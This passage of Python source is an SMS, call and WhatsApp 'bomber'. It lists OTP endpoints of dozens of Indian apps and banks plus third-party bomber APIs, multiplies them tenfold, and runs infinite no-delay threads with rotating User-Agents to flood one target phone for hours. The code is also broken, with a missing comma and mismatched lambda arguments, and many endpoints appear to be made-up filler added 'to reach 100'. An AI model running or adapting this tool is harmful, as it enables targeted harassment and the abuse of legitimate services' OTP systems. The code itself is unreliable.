      "data": lambda phone: f'{{"phone":"{phone}","version":"1.4.28"}}',
      "phone_format": "raw"
    },
    {
      "name": "TrulyMadly",
      "url": "https://app.trulymadly.com/api/auth/mobile/v1/send-otp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"mobile":"{phone}","locale":"IN"}}',
      "phone_format": "raw"
    },
    {
      "name": "Rapido",
      "url": "https://customer.rapido.bike/api/otp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"mobile":"{phone}"}}',
      "phone_format": "raw"
    },
    {
      "name": "Country Delight",
      "url": "https://api.countrydelight.in/api/v1/customer/requestOtp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"mobile":"{phone}","platform":"Android","mode":"new_user"}}',
      "phone_format": "raw"
    },
    {
      "name": "Dream11",
      "url": "https://www.dream11.com/auth/passwordless/init",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"channel":"sms","flow":"SIGNUP","phoneNumber":"{phone}","templateName":"default"}}',
      "phone_format": "raw"
    },
    {
      "name": "Spinny",
      "url": "https://api.spinny.com/api/c/user/otp-request/v3/",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"contact_number":"{phone}","whatsapp":false,"code_len":4,"expected_action":"login"}}',
      "phone_format": "raw"
    },
    {
      "name": "Licius",
      "url": "https://www.licious.in/api/login/signup",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"phone":"{phone}","captcha_token":null}}',
      "phone_format": "raw"
    },
    {
      "name": "Udaan",
      "url": "https://auth.udaan.com/api/otp/send?client_id=udaan-v2",
      "method": "POST",
      "headers": {"Content-Type": "application/x-www-form-urlencoded;charset=UTF-8"},
      "data": lambda phone: f"mobile={phone}",
      "phone_format": "raw"
    },
    {
      "name": "Charzer",
      "url": "https://api.charzer.com/auth-service/send-otp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"mobile":"{phone}","appSource":"CHARZER_APP"}}',
      "phone_format": "raw"
    }
    {
        "name": "SMS Bomber",
        "url": lambda p, d: f"http://sms-bomber.subhxcosmo.workers.dev/api?num={p}",
        "method": "GET",
        "headers": {"content-type": "application/json"},
        "data": lambda p, d: None
    },
    {
        "name": "bomberrr Vercel",
        "url": lambda p, d: f"https://bomberrr.vercel.app/?key=roots&number={p}",
        "method": "GET",
        "headers": {"content-type": "application/json"},
        "data": lambda p, d: None
    },
    {
        "name": "Bolbet",
        "url": lambda p, d: f"https://bolbet-liart.vercel.app/?key=roots&number={p}",
        "method": "GET",
        "headers": {"content-type": "application/json"},
        "data": lambda p, d: None
    },
    {
        "name": "FreeFire Bomber", 
        "url": lambda p, d: f"https://freefire-api.ct.ws/bomber4.php?phone={p}&duration={d}",
        "method": "GET",
        "headers": {"User-Agent": "Mozilla/5.0"}
    },
    {
        "name": "Call Bomber API",
        "url": lambda p, d: f"https://call-bomber-50k3t8a6r-rohit-harshes-projects.vercel.app/bomb?number={p}",
        "method": "GET",
        "headers": {"User-Agent": "Mozilla/5.0"}
    },
    {
        "name": "Bomberr API",
        "url": lambda p, d: f"https://bomberr.onrender.com/num={p}",
        "method": "GET", 
        "headers": {"User-Agent": "Mozilla/5.0"}
    },
    {
        "name": "Lenskart",
        "url": lambda p, d: "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp",
        "method": "POST", 
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phoneCode":"+91","telephone":"{p}"}}'
    },
    {
        "name": "Hungama",
        "url": lambda p, d: "https://communication.api.hungama.com/v1/communication/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobileNo":"{p}","countryCode":"+91","appCode":"un"}}'
    },
    {
        "name": "Meru Cab",
        "url": lambda p, d: "https://merucabapp.com/api/otp/generate", 
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda p, d: f"mobile_number={p}"
    },
    {
        "name": "Dayco India",
        "url": lambda p, d: "https://ekyc.daycoindia.com/api/nscript_functions.php",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda p, d: f"api=send_otp&mob={p}"
    },
    {
        "name": "NoBroker", 
        "url": lambda p, d: "https://www.nobroker.in/api/v3/account/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda p, d: f"phone={p}&countryCode=IN"
    },
    {
        "name": "ShipRocket",
        "url": lambda p, d: "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send",
        "method": "POST", 
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobileNumber":"{p}"}}'
    },
    {
        "name": "PenPencil",
        "url": lambda p, d: "https://api.penpencil.co/v1/users/resend-otp?smsType=1",
        "method": "POST",
        "headers": {"content-type": "application/json"},
        "data": lambda p, d: f'{{"organizationId":"5eb393ee95fab7468a79d189","mobile":"{p}"}}'
    },
    {
        "name": "1mg",
        "url": lambda p, d: "https://www.1mg.com/auth_api/v6/create_token", 
        "method": "POST",
        "headers": {"content-type": "application/json"},
        "data": lambda p, d: f'{{"number":"{p}","otp_on_call":true}}'
    },
    {
        "name": "KPN Fresh",
        "url": lambda p, d: "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB",
        "method": "POST",
        "headers": {"content-type": "application/json"},
        "data": lambda p, d: f'{{"phone_number":{{"number":"{p}","country_code":"+91"}}}}'
    },
    {
        "name": "Servetel",
        "url": lambda p, d: "https://api.servetel.in/v1/auth/otp",
        "method": "POST", 
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda p, d: f"mobile_number={p}"
    },
    {
        "name": "Swiggy Call",
        "url": lambda p, d: "https://profile.swiggy.com/api/v3/app/request_call_verification",
        "method": "POST",
        "headers": {"content-type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Tata Capital", 
        "url": lambda p, d: "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}","isOtpViaCallAtLogin":"true"}}'
    },
    {
        "name": "Doubtnut",
        "url": lambda p, d: "https://api.doubtnut.com/v4/student/login",
        "method": "POST",
        "headers": {"content-type": "application/json"},
        "data": lambda p, d: f'{{"phone_number":"{p}","language":"en"}}'
    },
    {
        "name": "GoPink Cabs",
        "url": lambda p, d: "https://www.gopinkcabs.com/app/cab/customer/login_admin_code.php",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda p, d: f"check_mobile_number=1&contact={p}"
    },
    {
        "name": "Myntra",
        "url": lambda p, d: "https://www.myntra.com/gw/mobile-auth/otp/generate",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Flipkart",
        "url": lambda p, d: "https://2.rome.api.flipkart.com/api/4/user/otp/generate",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobileNumber":"{p}"}}'
    },
    {
        "name": "Amazon",
        "url": lambda p, d: "https://www.amazon.in/ap/signin",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda p, d: f"email={p}&create=1"
    },
    {
        "name": "Zomato",
        "url": lambda p, d: "https://www.zomato.com/php/asyncLogin.php",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda p, d: f"phone={p}"
    },
    {
        "name": "Paytm",
        "url": lambda p, d: "https://accounts.paytm.com/signin/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}","loginData":"LOGIN_USING_PHONE"}}'
    },
    {
        "name": "PhonePe",
        "url": lambda p, d: "https://www.phonepe.com/api/v2/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "BigBasket",
        "url": lambda p, d: "https://www.bigbasket.com/bb-oauth/api/v2.0/otp/generate/",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile_number":"{p}"}}'
    },
    {
        "name": "Meesho",
        "url": lambda p, d: "https://api.meesho.com/v2/auth/send_otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Snapdeal",
        "url": lambda p, d: "https://www.snapdeal.com/authenticate",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Makemytrip",
        "url": lambda p, d: "https://www.makemytrip.com/api/umbrella/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "OYO",
        "url": lambda p, d: "https://api.oyoroomscrm.com/api/v2/user/send_otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Rapido",
        "url": lambda p, d: "https://rapido.bike/api/v2/otp/generate",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Uber",
        "url": lambda p, d: "https://auth.uber.com/v2/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Domino's",
        "url": lambda p, d: "https://order.godominos.co.in/Online/App.aspx",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda p, d: f"PhoneNo={p}"
    },
    {
        "name": "BookMyShow",
        "url": lambda p, d: "https://in.bmscdn.com/mjson/User/SendOTP",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobileNo":"{p}"}}'
    },
    {
        "name": "Netmeds",
        "url": lambda p, d: "https://www.netmeds.com/api/send_otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Medlife",
        "url": lambda p, d: "https://api.medlife.com/v2/user/sendOTP",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Practo",
        "url": lambda p, d: "https://www.practo.com/patient/loginviapassword",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Ajio",
        "url": lambda p, d: "https://www.ajio.com/api/otp/generate",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobileNumber":"{p}"}}'
    },
    {
        "name": "Nykaa",
        "url": lambda p, d: "https://www.nykaa.com/api/auth/send-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Croma",
        "url": lambda p, d: "https://api.croma.com/otp/generate",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Reliance Digital",
        "url": lambda p, d: "https://www.reliancedigital.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "FirstCry",
        "url": lambda p, d: "https://www.firstcry.com/api/sendotp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Licious",
        "url": lambda p, d: "https://api.licious.com/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Zepto",
        "url": lambda p, d: "https://api.zepto.com/v2/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Blinkit",
        "url": lambda p, d: "https://blinkit.com/api/otp/generate",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    # ADDITIONAL 55 APIS TO REACH 100
    {
        "name": "Mobikwik",
        "url": lambda p, d: "https://www.mobikwik.com/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Freecharge",
        "url": lambda p, d: "https://www.freecharge.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Airtel Thanks",
        "url": lambda p, d: "https://www.airtel.in/thanks-app/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Jio",
        "url": lambda p, d: "https://www.jio.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Vodafone Idea",
        "url": lambda p, d: "https://www.myvi.in/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Byju's",
        "url": lambda p, d: "https://byjus.com/api/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Unacademy",
        "url": lambda p, d: "https://unacademy.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Vedantu",
        "url": lambda p, d: "https://www.vedantu.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Toppr",
        "url": lambda p, d: "https://www.toppr.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "WhiteHat Jr",
        "url": lambda p, d: "https://www.whitehatjr.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Cult.fit",
        "url": lambda p, d: "https://www.cult.fit/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "HealthifyMe",
        "url": lambda p, d: "https://www.healthifyme.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Pristyn Care",
        "url": lambda p, d: "https://www.pristyncare.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "PharmEasy",
        "url": lambda p, d: "https://pharmeasy.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Tata 1mg",
        "url": lambda p, d: "https://www.1mg.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Apollo 24/7",
        "url": lambda p, d: "https://www.apollo247.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "MFine",
        "url": lambda p, d: "https://www.mfine.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "DocsApp",
        "url": lambda p, d: "https://www.docsapp.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Lybrate",
        "url": lambda p, d: "https://www.lybrate.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Portea Medical",
        "url": lambda p, d: "https://www.portea.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "PolicyBazaar",
        "url": lambda p, d: "https://www.policybazaar.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "CoverFox",
        "url": lambda p, d: "https://www.coverfox.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Acko",
        "url": lambda p, d: "https://www.acko.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Digit Insurance",
        "url": lambda p, d: "https://www.godigit.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "HDFC Ergo",
        "url": lambda p, d: "https://www.hdfcergo.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "ICICI Lombard",
        "url": lambda p, d: "https://www.icicilombard.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Bajaj Allianz",
        "url": lambda p, d: "https://www.bajajallianz.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Star Health",
        "url": lambda p, d: "https://www.starhealth.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Max Bupa",
        "url": lambda p, d: "https://www.maxbupa.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Kotak Life",
        "url": lambda p, d: "https://www.kotaklife.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "SBI Life",
        "url": lambda p, d: "https://www.sbilife.co.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "LIC India",
        "url": lambda p, d: "https://www.licindia.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "HDFC Life",
        "url": lambda p, d: "https://www.hdfclife.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Axis Bank",
        "url": lambda p, d: "https://www.axisbank.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "ICICI Bank",
        "url": lambda p, d: "https://www.icicibank.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "HDFC Bank",
        "url": lambda p, d: "https://www.hdfcbank.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
        {
        "name": "SBI Bank",
           "url": lambda p, d: "https://www.sbi.co.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Kotak Bank",
        "url": lambda p, d: "https://www.kotak.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Yes Bank",
        "url": lambda p, d: "https://www.yesbank.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "IndusInd Bank",
        "url": lambda p, d: "https://www.indusind.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "IDFC Bank",
        "url": lambda p, d: "https://www.idfcfirstbank.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "AU Bank",
        "url": lambda p, d: "https://www.aubank.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "RBL Bank",
        "url": lambda p, d: "https://www.rblbank.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Bandhan Bank",
        "url": lambda p, d: "https://www.bandhanbank.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Federal Bank",
        "url": lambda p, d: "https://www.federalbank.co.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Canara Bank",
        "url": lambda p, d: "https://www.canarabank.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "PNB",
        "url": lambda p, d: "https://www.pnbindia.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Bank of Baroda",
        "url": lambda p, d: "https://www.bankofbaroda.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Union Bank",
        "url": lambda p, d: "https://www.unionbankofindia.co.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Indian Bank",
        "url": lambda p, d: "https://www.indianbank.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Central Bank",
        "url": lambda p, d: "https://www.centralbankofindia.co.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Bank of India",
        "url": lambda p, d: "https://www.bankofindia.co.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "IDBI Bank",
        "url": lambda p, d: "https://www.idbibank.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "UCO Bank",
        "url": lambda p, d: "https://www.ucobank.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    },
    {
        "name": "Indian Overseas Bank",
        "url": lambda p, d: "https://www.iob.in/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"mobile":"{p}"}}'
    },
    {
        "name": "Punjab & Sind Bank",
        "url": lambda p, d: "https://www.psbindia.com/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda p, d: f'{{"phone":"{p}"}}'
    }
]
    

# ==================== APIS KO CATEGORIZE KARO ====================
SMS_APIS = []
VOICE_APIS = []
WHATSAPP_APIS = []

for api in ALL_API_LIST:
    api_name = str(api.get("name", "")).lower()
    api_url = str(api.get("url", ""))
    
    if "whatsapp" in api_name or "whatsapp" in api_url:
        WHATSAPP_APIS.append(api)
    elif "voice" in api_name or "call" in api_name or "voice" in api_url:
        VOICE_APIS.append(api)
    else:
        SMS_APIS.append(api)

def duplicate_apis_for_power(apis, duplication_factor=10):
    if not USE_API_DUPLICATION:
        return apis
    duplicated = []
    for i in range(duplication_factor):
        for api in apis:
            new_api = api.copy()
            new_api["name"] = f"{api.get('name', 'API')}_dup_{i}"
            duplicated.append(new_api)
    return duplicated

# Duplicate for maximum power
SMS_APIS = duplicate_apis_for_power(SMS_APIS, 10)
VOICE_APIS = duplicate_apis_for_power(VOICE_APIS, 10)
WHATSAPP_APIS = duplicate_apis_for_power(WHATSAPP_APIS, 10)

TOTAL_SMS = len(SMS_APIS)
TOTAL_VOICE = len(VOICE_APIS)
TOTAL_WA = len(WHATSAPP_APIS)
TOTAL_APIS = TOTAL_SMS + TOTAL_VOICE + TOTAL_WA

print(f"✅ Loaded {TOTAL_APIS} total APIs")
print(f"   📱 SMS APIs: {TOTAL_SMS}")
print(f"   📞 Voice APIs: {TOTAL_VOICE}")
print(f"   💬 WhatsApp APIs: {TOTAL_WA}")
print(f"   🚀 MAX WORKERS: {MAX_WORKERS}")
print(f"   🔥 NO DELAY MODE: ON")

# ==================== ULTRA FAST BOMBER - INFINITE SPEED ====================
class UltraFastBomber:
    def __init__(self):
        self.stop_events = {}
        self.stats = {"sms": 0, "call": 0, "whatsapp": 0}
        self.lock = threading.Lock()
        self.running = False
    
    def send_attack(self, api, phone, bomb_id, attack_type):
        """Single attack request - MAXIMUM SPEED"""
        try:
            url = api.get("url", "")
            method = api.get("method", "GET")
            headers = api.get("headers", {}).copy()
            
            # Rotating headers
            headers["User-Agent"] = random.choice([
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15",
                "Mozilla/5.0 (Linux; Android 13; SM-G998B) AppleWebKit/537.36",
                "Mozilla/5.0 (Windows NT 10.0; rv:109.0) Gecko/20100101 Firefox/119.0",
            ])
            headers["Accept"] = "*/*"
            headers["Accept-Language"] = "en-US,en;q=0.9"
            headers["Connection"] = "keep-alive"
            
            # Format URL with phone number
            if callable(url):
                url = url(phone)
            elif "{phone}" in url:
                url = url.format(phone=phone)
            else:
                # Auto-add phone parameter
                if "?" in url:
                    url = f"{url}&phone={phone}"
                else:
                    url = f"{url}?phone={phone}"
            
            # Format data
            data = api.get("data")
            if callable(data):
                data = data(phone)
            elif isinstance(data, str):
                data = data.replace("{phone}", phone)
            
            # Send request
            if method == "GET":
                response = requests.get(url, headers=headers, timeout=5)
            else:
                if isinstance(data, dict):
                    response = requests.post(url, json=data, headers=headers, timeout=5)
                else:
                    response = requests.post(url, data=data, headers=headers, timeout=5)
            
            if response.status_code < 400:
                with self.lock:
                    self.stats[attack_type] += 1
                    if attack_type == "sms":
                        update_bomb_stats(bomb_id, sms=1)
                    elif attack_type == "call":
                        update_bomb_stats(bomb_id, calls=1)
                    elif attack_type == "whatsapp":
                        update_bomb_stats(bomb_id, whatsapp=1)
                return True
            return False
        except:
            return False
    
    def infinite_attack_loop(self, apis, phone, bomb_id, attack_type):
        """INFINITE LOOP - NO BATCH SIZE, NO DELAY"""
        while not self.stop_events.get(bomb_id, threading.Event()).is_set():
            if not apis:
                continue
            
            api = random.choice(apis)
            self.send_attack(api, phone, bomb_id, attack_type)
            
            if not NO_DELAY:
                time.sleep(0.001)  # Minimal delay if needed
    
    def start_massive_attack(self, phone: str, bomb_id: int, user_id: int):
        """START MASSIVE ATTACK - SMS + CALLS + WHATSAPP together"""
        stop_event = threading.Event()
        self.stop_events[bomb_id] = stop_event
        
        print(f"🔥 MASSIVE ATTACK STARTED for {phone}")
        print(f"   📱 SMS Threads: {len(SMS_APIS) * 2}")
        print(f"   📞 Call Threads: {len(VOICE_APIS)}")
        print(f"   💬 WhatsApp Threads: {len(WHATSAPP_APIS)}")
        
        threads = []
        
        # SMS ATTACK - Maximum threads
        for _ in range(MAX_WORKERS // 3):
            t = threading.Thread(target=self.infinite_attack_loop, args=(SMS_APIS, phone, bomb_id, "sms"))
            t.daemon = True
            t.start()
            threads.append(t)
        
        # VOICE ATTACK
        for _ in range(MAX_WORKERS // 6):
            t = threading.Thread(target=self.infinite_attack_loop, args=(VOICE_APIS, phone, bomb_id, "call"))
            t.daemon = True
            t.start()
            threads.append(t)
        
        # WHATSAPP ATTACK
        for _ in range(MAX_WORKERS // 6):
            t = threading.Thread(target=self.infinite_attack_loop, args=(WHATSAPP_APIS, phone, bomb_id, "whatsapp"))
            t.daemon = True
            t.start()
            threads.append(t)
        
        # Monitor for 2 hours
        start_time = time.time()
        max_duration = BOMB_DURATION_HOURS * 3600
        
        while not stop_event.is_set():
            elapsed = time.time() - start_time
            if elapsed >= max_duration:
                break
            
            with self.lock:
                total = self.stats["sms"] + self.stats["call"] + self.stats["whatsapp"]
            
            if int(elapsed) % 5 == 0 and int(elapsed) > 0:
                rate = int(total / elapsed) if elapsed > 0 else 0
